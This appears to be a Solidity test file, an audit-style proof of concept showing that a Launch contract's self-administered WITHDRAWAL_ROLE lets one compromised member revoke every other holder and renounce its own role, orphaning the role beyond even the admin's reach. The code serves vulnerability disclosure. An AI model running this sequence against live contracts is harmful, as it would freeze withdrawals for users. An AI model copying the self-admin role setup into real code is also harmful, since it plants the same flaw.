// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L07b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        address attacker = address(0xBAD);
        address member2 = address(0xCAFE);
        address newMember = address(0xBEEF);
        _attacker(attacker);
        _victim(member2);
        _protocol(address(launch));

        // Normal setup: the trusted withdrawal address manages its own role and adds two members.
        // One of them (attacker) later turns out to be compromised.
        vm.startPrank(testWithdrawalAddress);
        launch.grantRole(WITHDRAWAL_ROLE, attacker);
        launch.grantRole(WITHDRAWAL_ROLE, member2);
        vm.stopPrank();

        // Probe 1: member2 grants WITHDRAWAL_ROLE to newMember (legitimate, succeeds)
        bytes memory data1 = abi.encodeWithSelector(
            launch.grantRole.selector, WITHDRAWAL_ROLE, newMember
        );
        vm.prank(member2);
        bool okBefore = _probe("grant_role", address(launch), data1);
        assertTrue(okBefore, "probe1 failed");

        // Attack: the compromised member revokes every other holder and renounces its own role.
        // Because _setRoleAdmin(WITHDRAWAL_ROLE, WITHDRAWAL_ROLE), the role is permanently orphaned.
        vm.startPrank(attacker);
        launch.revokeRole(WITHDRAWAL_ROLE, testWithdrawalAddress);
        launch.revokeRole(WITHDRAWAL_ROLE, member2);
        launch.renounceRole(WITHDRAWAL_ROLE, attacker);
        vm.stopPrank();

        // Probe 2: member2 tries to grant the role to a fresh member (reverts)
        bytes memory data2 = abi.encodeWithSelector(
            launch.grantRole.selector, WITHDRAWAL_ROLE, address(0xF00D)
        );
        vm.prank(member2);
        bool okAfter = _probe("grant_role", address(launch), data2);
        assertFalse(okAfter, "probe2 should revert");

        // Even the protocol admin cannot recover the role (role admin is WITHDRAWAL_ROLE itself)
        vm.prank(admin.addr);
        (bool adminOk,) = address(launch).call(
            abi.encodeWithSelector(launch.grantRole.selector, WITHDRAWAL_ROLE, newMember)
        );
        assertFalse(adminOk, "admin should not be able to grant WITHDRAWAL_ROLE");
    }
}
